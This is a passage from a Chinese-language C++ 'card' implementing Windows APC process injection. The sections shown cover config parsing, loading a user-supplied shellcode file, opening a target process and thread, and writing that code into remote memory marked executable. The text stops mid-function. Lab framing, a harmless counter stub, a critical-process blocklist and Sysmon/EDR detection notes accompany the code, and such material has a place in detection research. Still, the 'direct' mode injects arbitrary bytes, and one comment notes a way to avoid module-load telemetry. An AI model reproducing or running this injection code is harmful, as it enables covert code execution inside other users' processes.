检测/噪声：无独立系统行为，随主流程各阶段触发；日志为本程序自产记录，重定向到文件由调用方 shell 完成。

### 3. UTF-8 校验与最小 JSON 对象解析

本段提供配置解析前置校验：`validUtf8` 按 RFC 3629 拒绝非法编码，`JsonReader` 解析 RFC 8259 对象子集并拒绝 BOM、重复键、尾随内容与 `NaN`/`Infinity`，同时记录每个字段的值类型供四层合并时按 D02 第 3.2 节区分 `E_JSON` 与 `E_VERIFY`。

```cpp
// 特殊用户APC注入.cpp 第 3/10 段：UTF-8 校验与最小 JSON 对象解析
// validUtf8：逐码点校验 UTF-8；输入完整配置文本，返回 false 表示截断、续字节非法、过长编码、越界或代理项。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                   (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
        for (size_t k = 1; k < n; ++k)
            if ((static_cast<unsigned char>(s[i + k]) & 0xC0) != 0x80) return false;
        unsigned int cp = c & (n == 2 ? 0x1F : n == 3 ? 0x0F : 0x07);
        for (size_t k = 1; k < n; ++k)
            cp = (cp << 6) | (static_cast<unsigned char>(s[i + k]) & 0x3F);
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) || (n == 4 && cp < 0x10000))
            return false;  // 拒绝过长编码
        if (cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// appendUtf8：把 \uXXXX 解析出的码点编码为 UTF-8；代理对在 parseString 中先合并成一个码点。
void appendUtf8(std::string& out, unsigned int cp) {
    if (cp < 0x80) out += static_cast<char>(cp);
    else if (cp < 0x800) {
        out += static_cast<char>(0xC0 | (cp >> 6));
        out += static_cast<char>(0x80 | (cp & 0x3F));
    } else if (cp < 0x10000) {
        out += static_cast<char>(0xE0 | (cp >> 12));
        out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
        out += static_cast<char>(0x80 | (cp & 0x3F));
    } else {
        out += static_cast<char>(0xF0 | (cp >> 18));
        out += static_cast<char>(0x80 | ((cp >> 12) & 0x3F));
        out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
        out += static_cast<char>(0x80 | (cp & 0x3F));
    }
}
// JsonReader：只读字符串上的递归下降解析器；仅输出顶层对象的字段与值类型，忽略嵌套结构内部细节。
class JsonReader {
public:
    explicit JsonReader(const std::string& s) : s_(s) {}
    // parse：要求顶层为对象、无尾随内容、无重复键；成功返回 true，失败写入原因 detail。
    bool parse(std::map<std::string, JsonMember>& out, std::string& detail) {
        skipWs();
        if (p_ >= s_.size() || s_[p_] != '{') { detail = "top-level object required"; return false; }
        ++p_; skipWs();
        if (p_ < s_.size() && s_[p_] == '}') { ++p_; return finish(detail); }
        while (true) {
            std::string key;
            if (!parseString(key)) { detail = "invalid object key"; return false; }
            skipWs();
            if (p_ >= s_.size() || s_[p_] != ':') { detail = "colon required"; return false; }
            ++p_; skipWs();
            JsonMember m;
            if (!parseValue(m)) { detail = "invalid object value"; return false; }
            if (!out.emplace(key, std::move(m)).second) { detail = "duplicate key"; return false; }
            skipWs();
            if (p_ >= s_.size()) { detail = "unterminated object"; return false; }
            if (s_[p_] == '}') { ++p_; return finish(detail); }
            if (s_[p_] != ',') { detail = "comma required"; return false; }
            ++p_; skipWs();
        }
    }
private:
    const std::string& s_;
    size_t p_ = 0;
    void skipWs() {
        while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\r' || s_[p_] == '\n')) ++p_;
    }
    bool hex4(unsigned int& v) {
        if (p_ + 4 > s_.size()) return false;
        v = 0;
        for (int i = 0; i < 4; ++i) {
            char c = s_[p_++];
            v <<= 4;
            if (c >= '0' && c <= '9') v |= static_cast<unsigned int>(c - '0');
            else if (c >= 'a' && c <= 'f') v |= static_cast<unsigned int>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') v |= static_cast<unsigned int>(c - 'A' + 10);
            else return false;
        }
        return true;
    }
    bool parseString(std::string& out) {
        if (p_ >= s_.size() || s_[p_] != '"') return false;
        ++p_; out.clear();
        while (p_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[p_++]);
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c != '\\') { out += static_cast<char>(c); continue; }
            if (p_ >= s_.size()) return false;
            char e = s_[p_++];
            switch (e) {
                case '"': case '\\': case '/': out += e; break;
                case 'b': out += '\b'; break; case 'f': out += '\f'; break;
                case 'n': out += '\n'; break; case 'r': out += '\r'; break;
                case 't': out += '\t'; break;
                case 'u': {
                    unsigned int cp = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {
                        // 高代理项须紧跟 \uDC00-\uDFFF 低代理项，否则为非法 Unicode。
                        if (p_ + 2 > s_.size() || s_[p_] != '\\' || s_[p_ + 1] != 'u') return false;
                        p_ += 2; unsigned int lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                    appendUtf8(out, cp); break;
                }
                default: return false;
            }
        }
        return false;
    }
    bool parseNumber(std::string& out) {
        size_t start = p_;
        if (p_ < s_.size() && s_[p_] == '-') ++p_;
        if (p_ >= s_.size()) return false;
        if (s_[p_] == '0') ++p_;
        else if (s_[p_] >= '1' && s_[p_] <= '9') {
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
        } else return false;
        if (p_ < s_.size() && s_[p_] == '.') {
            ++p_;
            if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
        }
        if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) {
            ++p_;
            if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;
            if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
        }
        out = s_.substr(start, p_ - start);
        return true;
    }
    bool parseValue(JsonMember& m) {
        if (p_ >= s_.size()) return false;
        if (s_[p_] == '"') { m.kind = JsonKind::String; return parseString(m.text); }
        if (s_[p_] == '-' || (s_[p_] >= '0' && s_[p_] <= '9')) {
            m.kind = JsonKind::Number; return parseNumber(m.text);
        }
        auto lit = [&](const char* word) {
            size_t n = std::strlen(word);
            if (s_.compare(p_, n, word) != 0) return false;
            p_ += n; return true;
        };
        if (lit("true")) { m.kind = JsonKind::Bool; m.text = "true"; return true; }
        if (lit("false")) { m.kind = JsonKind::Bool; m.text = "false"; return true; }
        if (lit("null")) { m.kind = JsonKind::Null; m.text = "null"; return true; }
        return false;  // NaN/Infinity、数组与对象字面量不在配置字段允许范围内
    }
    bool finish(std::string& detail) {
        skipWs();
        if (p_ != s_.size()) { detail = "trailing content"; return false; }
        return true;
    }
};
```
条件：见卡头前提；本段另需配置文件为合法 UTF-8 无 BOM 文本；最小解析器只接受顶层对象与标量字段值，满足本卡 5 个字段的配置形状。
检测/噪声：无独立行为，随 `config.load` 触发；解析失败只返回短原因与字段名，不回显配置原文或字段值。

### 4. 命令行参数解析与四层配置合并

本段实现 D02 第 3 节四层合并：`parseCli` 读取命令行选项，`loadConfig` 按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」计算最终值并校验范围、枚举与路径；类型不符归 `E_VERIFY`(3)，参数/越界/枚举非法归 `E_ARG`(1)，显式配置不存在归 `E_ARG`(1)、被拒归 `E_PERM`(4)。

```cpp
// 特殊用户APC注入.cpp 第 4/10 段：命令行参数解析与四层配置合并
// parseDecimalU32：严格十进制无符号整数解析；拒绝空串、符号与前后缀，失败返回 false。
bool parseDecimalU32(const std::string& s, DWORD& v) {
    if (s.empty()) return false;
    unsigned long long acc = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        acc = acc * 10 + static_cast<unsigned int>(c - '0');
        if (acc > 0xFFFFFFFFULL) return false;
    }
    v = static_cast<DWORD>(acc);
    return true;
}
// parseCli：解析命令行到 raw/prio 合并表与布尔开关；未知参数、缺值或数值格式错误抛 E_ARG(1)。
void parseCli(int argc, char** argv, std::map<std::string, std::string>& raw,
              std::map<std::string, int>& prio, Options& o) {
    auto put = [&](const std::string& k, const std::string& v) {
        raw[k] = v; prio[k] = 4;  // 4 = 命令行最高优先级
    };
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto val = [&]() -> std::string {
            if (i + 1 >= argc) throw CardError(1, "E_ARG", "missing value for " + a);
            return argv[++i];
        };
        if (a == "--help") { o.help = true; }
        else if (a == "--selftest") { o.selftest = true; }
        else if (a == "--early-trigger") { o.earlyTrigger = true; }
        else if (a == "--config") put("config_file", val());
        else if (a == "--pid") put("target_pid", val());
        else if (a == "--tid") put("target_tid", val());
        else if (a == "--shellcode") put("shellcode_file", val());
        else if (a == "--log-level") put("log_level", val());
        else if (a == "--queue-api") put("queue_api", val());
        else if (a == "--layout") put("layout", val());
        else if (a == "--protect") put("protect", val());
        else if (a == "--wait-ms") put("wait_ms", val());
        else throw CardError(1, "E_ARG", "unknown option: " + a.substr(0, 64));
    }
}
// readConfigFile：读取 JSON 配置；显式路径不存在抛 E_ARG(1)、访问被拒抛 E_PERM(4)、语法/编码问题抛 E_JSON(3)。
bool readConfigFile(const std::string& path, bool explicitPath,
                    std::map<std::string, JsonMember>& fields, std::string& detail) {
    std::wstring wpath = wideFromUtf8(path);
    if (wpath.empty()) throw CardError(1, "E_ARG", "invalid config path");
    HANDLE h = CreateFileW(wpath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (explicitPath) {
            if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "config read denied: " + winErr(e));
            throw CardError(1, "E_ARG", "explicit config missing: " + winErr(e));
        }
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) return false;
        throw CardError(4, "E_PERM", "config read denied: " + winErr(e));
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || sz.QuadPart > kMaxCfgBytes) {
        CloseHandle(h);
        throw CardError(3, "E_JSON", "config size out of range (1..1048576)");
    }
    std::string text(static_cast<size_t>(sz.QuadPart), '\0');
    DWORD got = 0;
    BOOL ok = ReadFile(h, &text[0], static_cast<DWORD>(text.size()), &got, nullptr);
    CloseHandle(h);
    if (!ok || got != text.size()) throw CardError(2, "E_INTERNAL", "config read failed");
    if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&
        static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF) {
        throw CardError(3, "E_JSON", "UTF-8 BOM not allowed");
    }
    if (!validUtf8(text)) throw CardError(3, "E_JSON", "invalid UTF-8 in config");
    JsonReader r(text);
    if (!r.parse(fields, detail)) throw CardError(3, "E_JSON", "config JSON: " + detail);
    return true;
}
// loadConfig：执行四层合并与全部字段校验，返回合并后的 Options；未知 JSON 字段仅在 WARN 记录字段名。
Options loadConfig(int argc, char** argv) {
    Options o;
    std::map<std::string, std::string> raw;
    std::map<std::string, int> prio;
    emitLog(0, "DEBUG", "config.load", 0, "starting four-layer config merge");
    parseCli(argc, argv, raw, prio, o);
    if (o.help) return o;
    auto merge = [&](const std::string& k, const std::string& v, int p) {
        if (p >= (prio.count(k) ? prio[k] : 0)) { raw[k] = v; prio[k] = p; }
    };
    merge("target_pid", std::to_string(CSKF_TARGET_PID_DEFAULT), 1);
    merge("target_tid", std::to_string(CSKF_TARGET_TID_DEFAULT), 1);
    merge("shellcode_file", CSKF_SHELLCODE_FILE_DEFAULT, 1);
    merge("log_level", CSKF_LOG_LEVEL_DEFAULT, 1);
    merge("queue_api", "qua", 1); merge("layout", "direct", 1);
    merge("protect", "rx", 1); merge("wait_ms", "0", 1);
    std::string cfgPath = raw.count("config_file") ? raw["config_file"] : std::string(CSKF_CONFIG_DEFAULT);
    bool cfgExplicit = raw.count("config_file") != 0;
    // JSON 字段层（优先级 2）：字段类型不符按 D02 归 E_VERIFY，未知字段记录字段名而不打印值。
    std::map<std::string, JsonMember> fields; std::string detail;
    std::string cfgSource = CSKF_CONFIG_DEFAULT;
    const char* envCfg = std::getenv("CSKF_CONFIG");
    if (!cfgExplicit && envCfg && *envCfg) { cfgPath = envCfg; cfgExplicit = true; cfgSource = "CSKF_CONFIG"; }
    if (cfgExplicit) o.configPath = cfgPath;
    bool jsonLoaded = readConfigFile(cfgPath, cfgExplicit, fields, detail);
    o.jsonLoaded = jsonLoaded;
    if (!jsonLoaded) emitLog(2, "WARN", "config.default_missing", 0,
                             "default config absent; macro/env layers apply", nullptr);
    for (const auto& kv : fields) {
        static const char* known[] = {"target_pid","target_tid","shellcode_file","log_level"};
        bool isKnown = std::find(std::begin(known), std::end(known), kv.first) != std::end(known);
        if (!isKnown) { emitLog(2, "WARN", "config.unknown_field", 0,
                                "ignored unknown field: " + kv.first.substr(0, 64)); continue; }
        bool wantNum = (kv.first == "target_pid" || kv.first == "target_tid");
        bool typeOk = wantNum ? (kv.second.kind == JsonKind::Number)
                              : (kv.second.kind == JsonKind::String);
        if (!typeOk) throw CardError(3, "E_VERIFY", "field type mismatch: " + kv.first);
        merge(kv.first, kv.second.text, 2);
    }
    // 环境变量层（优先级 3）：仅非空取值覆盖已有层，数字解析失败按 E_VERIFY 处理。
    const char* envPid = std::getenv("CSKF_TARGET_PID");
    const char* envTid = std::getenv("CSKF_TARGET_TID");
    const char* envShell = std::getenv("CSKF_SHELLCODE_FILE");
    const char* envLevel = std::getenv("CSKF_LOG_LEVEL");
    if (envPid && *envPid) merge("target_pid", envPid, 3);
    if (envTid && *envTid) merge("target_tid", envTid, 3);
    if (envShell && *envShell) merge("shellcode_file", envShell, 3);
    if (envLevel && *envLevel) merge("log_level", envLevel, 3);
    // 数值转换：来源为命令行/宏则错误归 E_ARG，来源为 JSON/环境则归 E_VERIFY。
    auto toU32 = [&](const std::string& k, DWORD& dst) {
        DWORD v = 0;
        if (!parseDecimalU32(raw[k], v))
            throw CardError(prio[k] >= 2 ? 3 : 1, prio[k] >= 2 ? "E_VERIFY" : "E_ARG", "invalid number: " + k);
        dst = v;
    };
    toU32("target_pid", o.targetPid);
    toU32("target_tid", o.targetTid);
    DWORD wait = 0; toU32("wait_ms", wait);
    o.waitMs = wait;
    o.shellcodePath = wideFromUtf8(raw["shellcode_file"]);
    o.logLevel = raw["log_level"];
    o.queueApi = raw["queue_api"]; o.layout = raw["layout"]; o.protect = raw["protect"];
    int lvl = levelOf(o.logLevel.c_str());
    if (lvl < 0) throw CardError(1, "E_ARG", "invalid log_level");
    g_logLevel = lvl;
    if (o.targetPid == 0 || o.targetPid == 4 || o.targetTid == 0) throw CardError(1, "E_ARG", "pid/tid out of range");
    if (o.waitMs > 600000) throw CardError(1, "E_ARG", "wait_ms out of range");
    if (o.shellcodePath.empty() || o.shellcodePath.size() > kMaxPathChars ||
        o.shellcodePath.find(L"..") != std::wstring::npos)
        throw CardError(1, "E_ARG", "shellcode_file path invalid");
    if (o.queueApi != "qua" && o.queueApi != "ntq" && o.queueApi != "ntqx" &&
        o.queueApi != "ntqx-special" && o.queueApi != "qua2")
        throw CardError(1, "E_ARG", "invalid queue-api");
    if (o.layout != "direct" && o.layout != "stub") throw CardError(1, "E_ARG", "invalid layout");
    if (o.protect != "rx" && o.protect != "rwx") throw CardError(1, "E_ARG", "invalid protect");
    emitLog(1, "INFO", "config.loaded", 0,
            "config loaded: pid=" + std::to_string(o.targetPid) + " tid=" + std::to_string(o.targetTid) +
            " api=" + o.queueApi + " layout=" + o.layout + " protect=" + o.protect +
            " wait_ms=" + std::to_string(o.waitMs) + " log_level=" + o.logLevel +
            " json_loaded=" + (jsonLoaded ? "1" : "0") + " cfg_src=" + cfgSource);
    return o;
}
```
条件：见卡头前提；本段另需 `CSKF_*` 环境变量在隔离靶场当前会话临时设置，不写入用户级或系统级环境；配置字段类型与取值范围按 D02 第 2、3 节。
检测/噪声：读配置文件不产生目标侧改动；`config.loaded` 只记合并结果与配置来源，不打印配置原文、桩内容或任何凭据；`config.unknown_field` 只记字段名。

### 5. 自备桩读取与只读自检

本段实现 `readShellcode`（用 `CreateFileW`/`GetFileSizeEx`/`ReadFile` 读取 1 B–16 MiB 的自备无害测试桩并校验实际读取长度）与 `runSelftest`（只做配置、桩文件与日志格式自检，绝不调用 `OpenProcess`/`OpenThread`/`VirtualAllocEx`/`QueueUserAPC`）。

```cpp
// 特殊用户APC注入.cpp 第 5/10 段：自备桩读取与只读自检
// readShellcode：读取 <SHELLCODE_FILE> 的原始字节；输入宽字符路径，返回字节向量；
// 大小越界、读取不完整或打开失败分别抛 E_ARG(1)、E_INTERNAL(2) 或 E_PERM(4)。
std::vector<BYTE> readShellcode(const std::wstring& path) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "shellcode open denied: " + winErr(e));
        throw CardError(1, "E_NOT_FOUND", "shellcode missing: " + winErr(e));
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 1 || sz.QuadPart > kMaxShellcodeBytes) {
        CloseHandle(h);
        throw CardError(1, "E_ARG", "shellcode size out of range (1..16777216)");
    }
    std::vector<BYTE> code(static_cast<size_t>(sz.QuadPart));
    DWORD got = 0;
    BOOL ok = ReadFile(h, code.data(), static_cast<DWORD>(code.size()), &got, nullptr);
    CloseHandle(h);
    if (!ok || got != code.size()) throw CardError(2, "E_INTERNAL", "shellcode read incomplete");
    emitLog(1, "INFO", "payload.loaded", 0, "test stub loaded", nullptr,
            static_cast<long long>(code.size()));
    return code;
}
// runSelftest：只读核对配置合并结果与桩文件可读性，输出摘要到 stdout；不触碰任何目标进程或线程。
void runSelftest(const Options& o) {
    emitLog(1, "INFO", "selftest.begin", 0, "read-only self-check started");
    std::vector<BYTE> code = readShellcode(o.shellcodePath);
    std::printf("selftest ok: pid=%lu tid=%lu api=%s layout=%s protect=%s stub_bytes=%zu no_target_touch=1\n",
                static_cast<unsigned long>(o.targetPid), static_cast<unsigned long>(o.targetTid),
                o.queueApi.c_str(), o.layout.c_str(), o.protect.c_str(), code.size());
    emitLog(1, "INFO", "selftest.ok", 0,
            "read-only self-check passed; no process or memory touched", nullptr,
            static_cast<long long>(code.size()));
}
```
条件：见卡头前提；`<SHELLCODE_FILE>` 须为自备无害测试桩文件；`--selftest` 只读取配置与桩文件，不产生跨进程副作用。
检测/噪声：文件读取只在调用方产生读文件行为；`payload.loaded` 只记字节数，不记桩内容、摘要或十六进制字节。

### 6. 系统进程护栏与进程/线程句柄打开

本段提供 `TargetSession`（聚合进程/线程句柄与远程内存状态，析构时按 `keep` 标志决定是否释放远程页并始终关闭句柄）、`baseName` / `isCriticalImage` 系统关键进程拒绝表、`detectMachine` 动态解析 `IsWow64Process2` 做同架构校验，以及 `openTarget` 完成 `OpenProcess(0x1038)`、`OpenThread` 与 TID 归属 PID 的核验。

```cpp
// 特殊用户APC注入.cpp 第 6/10 段：系统进程护栏与进程/线程句柄打开
// TargetSession：跨进程会话状态；析构在 keep=false 时释放已分配远程页，并始终关闭两枚句柄。
// 入队成功后由调用方置 keep=true：APC 是异步执行的，提前 VirtualFreeEx 会让投递时取指失败。
struct TargetSession {
    HANDLE proc = nullptr, thread = nullptr;
    PVOID remoteBase = nullptr;
    SIZE_T remoteBytes = 0;
    ULONG_PTR regionOffsetArg = 0;  // RCX/dwData 相对远程基址的偏移：direct=0，stub=0x10
    bool keep = false;
    bool suspended = false;
    DWORD suspendCount = 0;
    ~TargetSession() {
        if (proc && remoteBase && !keep) {
            VirtualFreeEx(proc, remoteBase, 0, MEM_RELEASE);
            emitLog(1, "INFO", "cleanup.freed", 0, "remote region released before enqueue");
        }
        if (thread) CloseHandle(thread);
        if (proc) CloseHandle(proc);
    }
};
// baseName：取 UTF-16 路径的最后一段并转小写，用于系统关键进程名比对。
std::wstring baseName(const std::wstring& path) {
    size_t slash = path.find_last_of(L"\\/");
    std::wstring name = slash == std::wstring::npos ? path : path.substr(slash + 1);
    std::transform(name.begin(), name.end(), name.begin(), [](wchar_t c) {
        return static_cast<wchar_t>(std::towlower(c));
    });
    return name;
}
// isCriticalImage：拒绝系统关键进程与 PPL 常见宿主；本卡不做 PPL/ACG 绕过。
bool isCriticalImage(const std::wstring& base) {
    static const wchar_t* kBlocked[] = {
        L"system", L"smss.exe", L"csrss.exe", L"wininit.exe", L"services.exe",
        L"lsass.exe", L"winlogon.exe", L"svchost.exe", L"fontdrvhost.exe", L"sihost.exe"
    };
    for (const wchar_t* item : kBlocked) if (base == item) return true;
    return false;
}
// detectMachine：动态解析 kernel32!IsWow64Process2 取有效机器类型；导出缺失返回 false。
// 采用 GetProcAddress 而非静态链接，避免在旧构建上出现加载期导入缺失。
using PFN_IS_WOW64_PROCESS2 = BOOL (WINAPI*)(HANDLE, USHORT*, USHORT*);
bool detectMachine(HANDLE hProc, USHORT& machine) {
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    auto fn = k32 ? reinterpret_cast<PFN_IS_WOW64_PROCESS2>(
        GetProcAddress(k32, "IsWow64Process2")) : nullptr;
    if (!fn) return false;
    USHORT native = 0;
    if (!fn(hProc, &machine, &native)) return false;
    return machine != 0;
}
// openTarget：打开自建靶进程与线程并校验护栏；任何失败抛受控错误，句柄由 TargetSession 析构回收。
void openTarget(const Options& o, TargetSession& s) {
    DWORD selfPid = GetCurrentProcessId();
    DWORD selfTid = GetCurrentThreadId();
    if (o.targetPid == selfPid || o.targetTid == selfTid)
        throw CardError(3, "E_VERIFY", "target pid/tid must not be current process/thread");
    // 0x1038 = PROCESS_QUERY_LIMITED_INFORMATION(0x1000) + VM_OPERATION(0x8) + VM_WRITE(0x20) + VM_READ(0x10)。
    s.proc = OpenProcess(0x1038, FALSE, o.targetPid);
    if (!s.proc) {
        DWORD e = GetLastError();
        emitLog(3, "ERROR", "guard.critical", e == ERROR_ACCESS_DENIED ? 4 : 2,
                "OpenProcess failed: " + winErr(e), winErr(e).c_str());
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "OpenProcess failed: " + winErr(e));
    }
    // 用有限查询权限取映像名，先拒绝系统关键进程再做任何内存操作。
    WCHAR image[MAX_PATH]{}; DWORD imgLen = MAX_PATH;
    if (!QueryFullProcessImageNameW(s.proc, 0, image, &imgLen))
        throw CardError(4, "E_PERM", "QueryFullProcessImageNameW failed: " + winErr(GetLastError()));
    std::wstring base = baseName(image);
    if (isCriticalImage(base)) throw CardError(3, "E_VERIFY", "critical system process rejected");
    emitLog(1, "INFO", "openprocess.ok", 0,
            "target process opened: pid=" + std::to_string(o.targetPid) + " granted=0x1038");
    // 同架构校验：64→32 或 32→64 排队 APC 会导致地址错误与目标崩溃（见 QueueUserAPC 文档备注）。
    USHORT selfMachine = 0, targetMachine = 0;
    if (!detectMachine(GetCurrentProcess(), selfMachine) || !detectMachine(s.proc, targetMachine))
        throw CardError(3, "E_VERIFY", "IsWow64Process2 unavailable");
    if (selfMachine != IMAGE_FILE_MACHINE_AMD64 || targetMachine != IMAGE_FILE_MACHINE_AMD64)
        throw CardError(3, "E_VERIFY", "architecture mismatch: AMD64 required");
    emitLog(1, "INFO", "arch.ok", 0, "architecture matched: self=0x8664 target=0x8664");
    // 0x0810 = THREAD_SET_CONTEXT(0x10) + THREAD_QUERY_LIMITED_INFORMATION(0x800)。
    // 提前触发加 THREAD_SUSPEND_RESUME(0x2)，等待线程对象加 SYNCHRONIZE(0x00100000)。
    DWORD access = 0x0810 | (o.earlyTrigger ? THREAD_SUSPEND_RESUME : 0) |
                   (o.waitMs ? SYNCHRONIZE : 0);
    s.thread = OpenThread(access, FALSE, o.targetTid);
    if (!s.thread) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : (e == ERROR_INVALID_HANDLE ? 1 : 2),
                        e == ERROR_ACCESS_DENIED ? "E_PERM" :
                        (e == ERROR_INVALID_HANDLE ? "E_NOT_FOUND" : "E_INTERNAL"),
                        "OpenThread failed: " + winErr(e));
    }
    // TID 可复用：核验线程确属 <TARGET_PID>，不一致时拒绝排队。
    if (GetProcessIdOfThread(s.thread) != o.targetPid)
        throw CardError(3, "E_VERIFY", "thread does not belong to target pid");
    emitLog(1, "INFO", "openthread.ok", 0,
            "target thread opened: tid=" + std::to_string(o.targetTid) + " verified_pid=1");
}
```
条件：见卡头前提；本段另需目标进程允许以 `0x1038` 打开且目标线程 DACL 允许 `THREAD_SET_CONTEXT`；`--early-trigger` 与 `--wait-ms` 会扩大线程句柄权限掩码。
检测/噪声：`OpenProcess(0x1038)` 与 `OpenThread(0x0810|...)` 是 Sysmon 10（`ProcessAccess`）与 EDR 跨进程句柄遥测的主信号；`QueryFullProcessImageNameW` 与 `IsWow64Process2` 为只读查询，无独立写入行为。

### 7. 远程内存分配、写入与保护切换

本段实现 `buildStubImage`（`--layout stub` 生成仅自增目标私有页计数标记的 24 字节无害桩，`--layout direct` 直接使用 `<SHELLCODE_FILE>` 字节）、`prepareRemoteMemory`（`VirtualAllocEx` → `WriteProcessMemory` → `ReadProcessMemory` 回读校验 → `VirtualProtectEx` → `FlushInstructionCache`）与写失败时的页释放。

```cpp
// 特殊用户APC注入.cpp 第 7/10 段：远程内存分配、写入与保护切换
// buildStubImage：构造 x64 无害 APC 桩；stub 布局返回 24 字节镜像（偏移 0x10 为 8 字节计数标记），
// direct 布局直接返回自备测试桩字节；不生成任何真实载荷或外部通信代码。
std::vector<BYTE> buildStubImage(const Options& o, const std::vector<BYTE>& code) {
    if (o.layout == "direct") return code;
    // 48 83 05 08 00 00 00 01 C3 = add qword ptr [rip+8], 1; ret。
    // 指令在偏移 8 处结束，RIP+8 指向偏移 0x10 的计数标记，9..15 用 NOP 填充对齐。
    static const BYTE stub[24] = {
        0x48, 0x83, 0x05, 0x08, 0x00, 0x00, 0x00, 0x01, 0xC3,
        0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
    };
    return std::vector<BYTE>(stub, stub + sizeof(stub));
}
// prepareRemoteMemory：分配并写入远程私有页，回读核对后切换可执行保护并刷新指令缓存；
// 任何步骤失败都抛受控错误，已分配的页由 TargetSession 析构在 keep=false 时释放。
void prepareRemoteMemory(const Options& o, const std::vector<BYTE>& code, TargetSession& s) {
    std::vector<BYTE> image = buildStubImage(o, code);
    DWORD initProtect = (o.protect == "rwx") ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
    // MEM_PRIVATE + MEM_COMMIT：不映射磁盘文件，因此不会产生 Sysmon 7 模块加载事件。
    s.remoteBase = VirtualAllocEx(s.proc, nullptr, image.size(),
                                  MEM_COMMIT | MEM_RESERVE, initProtect);
    if (!s.remoteBase) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "VirtualAllocEx failed: " + winErr(e));
    }
    s.remoteBytes = image.size();
    emitLog(1, "INFO", "alloc.ok", 0, "remote private region allocated",
            nullptr, static_cast<long long>(image.size()));
    SIZE_T written = 0;
    if (!WriteProcessMemory(s.proc, s.remoteBase, image.data(), image.size(), &written) ||
        written != image.size()) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "WriteProcessMemory failed: " + winErr(e));
    }
    emitLog(1, "INFO", "write.ok", 0, "remote stub written",
            nullptr, static_cast<long long>(written));
    // 回读校验使用 OpenProcess 请求中的 PROCESS_VM_READ(0x10)，确认写入内容与本地镜像一致。
    std::vector<BYTE> check(image.size()); SIZE_T got = 0;
    if (!ReadProcessMemory(s.proc, s.remoteBase, check.data(), check.size(), &got) ||
        got != image.size() || std::memcmp(check.data(), image.data(), image.size()) != 0)
        throw CardError(3, "E_VERIFY", "remote read-back mismatch");
    emitLog(1, "INFO", "verify.ok", 0, "remote read-back matched",
            nullptr, static_cast<long long>(got));
    // 先 RW 后 RX 是默认基线；--protect rwx 直接申请 RWX 并跳过二次改保护（仅靶场对照）。
    if (o.protect == "rx") {
        DWORD oldProtect = 0;
        if (!VirtualProtectEx(s.proc, s.remoteBase, image.size(), PAGE_EXECUTE_READ, &oldProtect)) {
            DWORD e = GetLastError();
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                            e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                            "VirtualProtectEx failed: " + winErr(e));
        }
        emitLog(1, "INFO", "protect.ok", 0, "remote region set PAGE_EXECUTE_READ");
    }
    if (!FlushInstructionCache(s.proc, s.remoteBase, image.size())) {
        DWORD e = GetLastError();
